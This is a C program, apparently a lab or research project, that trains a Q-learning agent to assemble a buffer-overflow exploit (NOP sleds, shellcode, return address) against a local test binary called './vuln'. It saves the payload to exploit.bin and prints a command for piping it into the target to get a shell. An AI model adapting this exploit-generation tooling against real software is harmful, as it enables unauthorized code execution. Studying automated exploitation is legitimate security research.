#include "agent_impl_3.h"
#include <stdlib.h>
#include <stdio.h>
#include "agent.h"
#include <stdbool.h>
#include <signal.h>

#define MAX_BLOCKS 128
#define OFFSET_SC  (MAX_BLOCKS + 1)        // 129
#define OFFSET_RET (2 * (MAX_BLOCKS + 1))  // 258
#define STATE_CRASH (4 * (MAX_BLOCKS + 1)) // 516
#define STATE_PWNED (STATE_CRASH + 1)      // 517

void print_payload(ExploitContext *ctx) {
    for (size_t i = 0; i < ctx->len; i++) {
        printf("%02x ", ctx->payload[i]);

        if ((i + 1) % 16 == 0)
            printf("\n");
    }
    printf("\n");
}

int main(void) {
    signal(SIGPIPE, SIG_IGN);
    srand(42);

    /* Initialisation du contexte métier */
    ExploitContext ctx;
    if (initExploitContext(&ctx, "./vuln") != 0) {
        fprintf(stderr, "Erreur : impossible de recuperer BUFFER_ADDR depuis ./vuln\n");
        return -1;
    }

    // exploitReset((void *)&ctx);

    // addNopSled8((void *)&ctx);
    // print_payload(&ctx);

    // addNopSled8((void *)&ctx);
    // print_payload(&ctx);

    // addNopSled8((void *)&ctx);
    // print_payload(&ctx);

    // addNopSled8((void *)&ctx);
    // print_payload(&ctx);

    // addNopSled8((void *)&ctx);
    // print_payload(&ctx);

    // addNopSled4((void *)&ctx);
    // print_payload(&ctx);

    // putShellcodeBefore((void *)&ctx);
    // print_payload(&ctx);

    // printf("\n\n");

    // putRetAddr((void *)&ctx);
    // print_payload(&ctx);

    // savePayloadToFile(&ctx, "payload.bin");

    // int n = runTargetBinary(&ctx);

    // switch (n) {
    //     case 0:
    //         printf("NORMAL\n");
    //         break;
    //     case 1:
    //         printf("CRASH\n");
    //         break;
    //     case 2:
    //         printf("SHELL_PWNED\n");
    //         break;
    //     default:
    //         printf("RESULTAT INATTENDU : %d\n", n);
    //         break;
    // }

    printf("[Init] Cible : %s | BUFFER_ADDR = 0x%lx\n\n", ctx.binaryPath, ctx.bufferAddr);

    /* Définition des états et des actions */
    int nStates = STATE_PWNED + 1; // 518
    RLState states[nStates];
    char state_labels[nStates][48];

    for (int sc = 0; sc <= 1; ++sc) {
        for (int ret = 0; ret <= 1; ++ret) {
            for (int i = 0; i <= MAX_BLOCKS; ++i) {
                int idx = i + (sc * OFFSET_SC) + (ret * OFFSET_RET);
                snprintf(state_labels[idx], sizeof(state_labels[idx]), "Len_%d_SC%d_RET%d", i * 4, sc, ret);
                states[idx].id = idx;
                states[idx].label = state_labels[idx];
                states[idx].context = &ctx;
            }
        }
    }

    states[STATE_CRASH].id = STATE_CRASH;
    states[STATE_CRASH].label = "Crash_EIP";
    states[STATE_CRASH].context = &ctx;

    states[STATE_PWNED].id = STATE_PWNED;
    states[STATE_PWNED].label = "Shell_PWNED";
    states[STATE_PWNED].context = &ctx;

    char* action_names[] = {
        "Add_8_NOPs", "Add_4_NOPs", "Put_Shellcode_Before", "Put_RetAddr"
    };

    ActionFunc actionsCalls[] = {
        addNopSled8, addNopSled4, putShellcodeBefore, putRetAddr
    };

    int nActions = 4;
    RLAction actions[nActions];

    for (int j = 0; j < nActions; ++j) {
        actions[j].id = j;
        actions[j].name = action_names[j];
        actions[j].execute = actionsCalls[j];
        actions[j].args = &ctx;
    }

    /* Création de l'environnement dynamique et du modèle */
    RLEnv *env = RLEnvCreateDynamic(
        nStates, nActions,
        states, actions,
        exploitStep, exploitReset,
        &ctx
    );

    RLModel *m = RLModelCreate(env);

    RLConfig config = {
        .gamma = 0.95f,
        .epsilon = 0.95f,
        .alpha = 0.25f,
        .steps = 25,
        .epochs = 5000
    };

    RLModelSetConfig(m, config);

    /* --- Q-Learning --- */
    printf("--- Entrainement Q-Learning sur le binaire reel ---\n");
    fflush(stdout);
    QLearning(m);

    /* -------- Création et Exécution de l'Agent -------- */
    RLEnvReset(env);
    ctx.verbose = true;

    RLAgent agent = {
        .name = "AutoExploit",
        .initialState = states[0],
        .goalState = states[STATE_PWNED],
        .maxIter = 25,
        .reward = 0,
        .sucess = false
    };

    printf("--- Lancement de l'Agent (Generation de l'exploit) ---\n");

    executeAgent(m, &agent);

    if (agent.sucess) {
        printf("\nMISSION REUSSIE ! Exploit genere (%zu octets).\n", ctx.len);
        savePayloadToFile(&ctx, "exploit.bin");
        printf("Tester l'exploit a la main : (cat exploit.bin; cat) | ./vuln\n");
    } else {
        printf("\nECHEC\n");
    }

    RLModelDelete(&m);
    RLEnvDelete(&env);

    return 0;
}
